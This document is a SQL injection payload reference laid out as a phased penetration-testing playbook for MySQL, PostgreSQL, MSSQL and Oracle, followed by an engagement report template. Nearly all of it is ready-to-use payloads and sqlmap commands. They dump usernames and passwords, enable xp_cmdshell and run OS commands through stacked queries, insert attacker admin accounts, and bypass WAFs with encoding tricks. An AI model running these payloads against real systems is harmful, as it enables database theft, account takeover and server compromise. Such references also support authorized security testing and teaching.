# SQL Injection Payload Reference

## Overview
Comprehensive SQL injection payload library covering all major injection types: UNION-based,
error-based, blind boolean, blind time-based, stacked queries, and second-order injection.
Includes WAF bypass techniques using comments, case variation, encoding, and alternative
syntax. Payloads target MySQL, PostgreSQL, MSSQL, and Oracle where noted.

## Prerequisites
```bash
# On attacker — Kali Linux
sudo apt-get update && sudo apt-get install -y sqlmap burpsuite

# Wordlists for fuzzing
ls /usr/share/seclists/Fuzzing/SQLi/

mkdir -p /workspace/output/TARGET_sqli
```

---

## Phase 1: Detection and Identification

Test for SQL injection presence before launching specific payloads.

```bash
# Basic detection payloads — inject into parameters
# Single quote test
'
''
' OR '1'='1
' OR '1'='1' --
' OR '1'='1' #
' OR '1'='1'/*

# Numeric parameter test
1 OR 1=1
1 OR 1=1--
1 OR 1=1#
1' OR '1'='1
1" OR "1"="1

# Error-triggering payloads
'
"
\
')
"))
`;

# Time-based detection
' OR SLEEP(5)--
'; WAITFOR DELAY '0:0:5'--
' || pg_sleep(5)--

# Automated detection with sqlmap
sqlmap -u "http://TARGET/page?id=1" --batch --level=3 --risk=2 \
  --output-dir=/workspace/output/TARGET_sqli/sqlmap_results

# POST parameter testing
sqlmap -u "http://TARGET/login" --data="user=admin&pass=test" \
  --batch --level=3 --risk=2 \
  --output-dir=/workspace/output/TARGET_sqli/sqlmap_post

# Cookie injection
sqlmap -u "http://TARGET/dashboard" --cookie="session=abc123; role=user" \
  --level=3 --batch \
  --output-dir=/workspace/output/TARGET_sqli/sqlmap_cookie
```

---

## Phase 2: UNION-Based Injection

Extract data by appending UNION SELECT to the original query.

```bash
# Step 1: Determine column count
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
# ... increment until error → previous number = column count

# Alternative: UNION SELECT NULL
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
# ... add NULLs until no error

# Step 2: Find displayable columns
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--
' UNION SELECT NULL,NULL,'a'--

# Step 3: Extract data (MySQL)
' UNION SELECT username,password,NULL FROM users--
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables WHERE table_schema=database()--
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT CONCAT(username,':',password),NULL,NULL FROM users--

# PostgreSQL
' UNION SELECT username,password,NULL FROM users--
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables WHERE table_schema='public'--
' UNION SELECT string_agg(column_name,','),NULL,NULL FROM information_schema.columns WHERE table_name='users'--

# MSSQL
' UNION SELECT username,password,NULL FROM users--
' UNION SELECT name,NULL,NULL FROM sysobjects WHERE xtype='U'--
' UNION SELECT name,NULL,NULL FROM syscolumns WHERE id=(SELECT id FROM sysobjects WHERE name='users')--

# Oracle
' UNION SELECT username,password,NULL FROM users--
' UNION SELECT table_name,NULL,NULL FROM all_tables--
' UNION SELECT column_name,NULL,NULL FROM all_tab_columns WHERE table_name='USERS'--

# Extract with sqlmap
sqlmap -u "http://TARGET/page?id=1" --technique=U --dump \
  --output-dir=/workspace/output/TARGET_sqli/union_dump
```

---

## Phase 3: Error-Based Injection

Force the database to reveal data through error messages.

```bash
# MySQL — extractvalue / updatexml
' AND extractvalue(1,CONCAT(0x7e,(SELECT version()),0x7e))--
' AND updatexml(1,CONCAT(0x7e,(SELECT user()),0x7e),1)--
' AND extractvalue(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),0x7e))--
' AND extractvalue(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(username,0x3a,password) FROM users),0x7e))--

# MySQL — double query (subquery error)
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--

# PostgreSQL — CAST error
' AND 1=CAST((SELECT version()) AS INT)--
' AND 1=CAST((SELECT string_agg(username||':'||password,',') FROM users) AS INT)--

# MSSQL — CONVERT error
' AND 1=CONVERT(INT,(SELECT @@version))--
' AND 1=CONVERT(INT,(SELECT TOP 1 username FROM users))--
' AND 1=CONVERT(INT,(SELECT TOP 1 username+':'+password FROM users))--

# Oracle — UTL_INADDR
' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual))--
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))--
```

---

## Phase 4: Blind Boolean-Based Injection

Infer data one bit/character at a time based on true/false application responses.

```bash
# MySQL — substring-based extraction
' AND SUBSTRING((SELECT database()),1,1)='a'--
' AND SUBSTRING((SELECT database()),1,1)>'m'--
' AND ASCII(SUBSTRING((SELECT database()),1,1))>96--

# Extract username character by character
' AND SUBSTRING((SELECT username FROM users LIMIT 1),1,1)='a'--
' AND SUBSTRING((SELECT username FROM users LIMIT 1),2,1)='d'--

# Binary search approach (efficient — max 7 requests per character)
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>64--
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>96--
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>112--
# ... narrow down to exact ASCII value

# PostgreSQL
' AND SUBSTRING((SELECT current_database()),1,1)='a'--

# MSSQL
' AND SUBSTRING((SELECT DB_NAME()),1,1)='a'--

# Automate with sqlmap
sqlmap -u "http://TARGET/page?id=1" --technique=B --dump --threads=10 \
  --output-dir=/workspace/output/TARGET_sqli/blind_boolean
```

---

## Phase 5: Blind Time-Based Injection

Use time delays to infer true/false when there's no visible difference in responses.

```bash
# MySQL — IF + SLEEP
' AND IF(1=1,SLEEP(5),0)--
' AND IF(SUBSTRING(database(),1,1)='a',SLEEP(5),0)--
' AND IF(ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>96,SLEEP(5),0)--

# MySQL — BENCHMARK (alternative to SLEEP)
' AND IF(1=1,BENCHMARK(10000000,SHA1('test')),0)--

# PostgreSQL — pg_sleep
' AND CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
' AND CASE WHEN (SUBSTRING(current_database(),1,1)='a') THEN pg_sleep(5) ELSE pg_sleep(0) END--

# MSSQL — WAITFOR DELAY
'; IF (1=1) WAITFOR DELAY '0:0:5'--
'; IF (SUBSTRING(DB_NAME(),1,1)='a') WAITFOR DELAY '0:0:5'--

# Oracle — DBMS_PIPE.RECEIVE_MESSAGE
' AND CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 0 END--

# Automate with sqlmap (time-based)
sqlmap -u "http://TARGET/page?id=1" --technique=T --time-sec=5 --dump \
  --output-dir=/workspace/output/TARGET_sqli/blind_time
```

---

## Phase 6: Stacked Queries and Second-Order Injection

### Stacked Queries
```bash
# Execute multiple SQL statements (MSSQL and PostgreSQL support this natively)
# MSSQL — enable xp_cmdshell
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE;--
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;--
'; EXEC xp_cmdshell 'whoami';--

# PostgreSQL — command execution
'; CREATE TABLE cmd_exec(cmd_output TEXT);--
'; COPY cmd_exec FROM PROGRAM 'id';--
'; SELECT * FROM cmd_exec;--

# Insert new admin user
'; INSERT INTO users(username,password,role) VALUES('attacker','hashed_pw','admin');--

# MySQL — stacked queries (only works with multi-query enabled)
'; INSERT INTO users VALUES('attacker','password','admin');--
```

### Second-Order Injection
```bash
# Payload stored now, executed later by a different query
# Example: register with username containing SQL injection
# Username: admin'--
# When the app later queries: SELECT * FROM users WHERE username='admin'--'
# The injection executes in a different context

# Registration payload
Username: ' UNION SELECT username,password FROM users WHERE '1'='1
# Stored in DB, triggers when profile is displayed

# Password reset payload
Email: admin@target.com' AND 1=CONVERT(INT,(SELECT password FROM users WHERE username='admin'))--
```

---

## Phase 7: WAF Bypass Techniques

Evade Web Application Firewalls with encoding and alternative syntax.

```bash
# Comment-based bypass
'/**/UNION/**/SELECT/**/username,password/**/FROM/**/users--
'/*!50000UNION*//*!50000SELECT*/username,password/*!50000FROM*/users--

# Case variation
' uNiOn SeLeCt username,password fRoM users--
' UnIoN sElEcT username,password FrOm users--

# URL encoding
%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--
%27%20OR%20%271%27%3D%271

# Double URL encoding
%2527%2520UNION%2520SELECT%2520username%252Cpassword%2520FROM%2520users--

# Hex encoding
' UNION SELECT 0x61646d696e,password FROM users--

# Whitespace alternatives
' UNION%09SELECT%0Ausername,password%0DFROM%0Busers--
'/**/UNION/**/SELECT/**/username,password/**/FROM/**/users--

# Using CONCAT to split keywords
' UNION SELECT CONCAT('us','ername'),password FROM users--

# No-space bypass
'UNION(SELECT(username),(password)FROM(users))--

# Sqlmap tamper scripts
sqlmap -u "http://TARGET/page?id=1" --tamper=space2comment,between,randomcase \
  --output-dir=/workspace/output/TARGET_sqli/waf_bypass
sqlmap -u "http://TARGET/page?id=1" --tamper=charencode,equaltolike \
  --output-dir=/workspace/output/TARGET_sqli/waf_bypass2
```

---

## Report Template

```bash
cat > /workspace/output/TARGET_sqli/report.md << 'RPTEOF'
# SQL Injection Assessment — Engagement Report

## Target
- **URL:** http://TARGET/vulnerable_page
- **Parameter:** id (GET)
- **Backend DB:** MySQL 8.0
- **WAF:** Cloudflare (bypassed via comment encoding)
- **Date:** $(date -u +"%Y-%m-%d %H:%M UTC")

## Injection Points Found

| # | Parameter | Type          | Technique       | Data Extracted      |
|---|-----------|---------------|-----------------|---------------------|
| 1 | id (GET)  | UNION-based   | 3-column UNION  | users table dumped  |
| 2 | search    | Blind Boolean | Binary search   | admin password hash |
| 3 | sort      | Error-based   | extractvalue    | DB version, tables  |

## Impact
- Full database read access achieved
- Admin credentials extracted
- 15,000 user records accessible

## Recommendations
1. Use parameterized queries / prepared statements exclusively
2. Implement input validation with strict allowlists
3. Apply least-privilege database accounts for application connections
4. Enable WAF rules specifically for SQL injection patterns
5. Conduct regular code reviews for raw SQL concatenation
RPTEOF

echo "[+] Report saved to /workspace/output/TARGET_sqli/report.md"
```
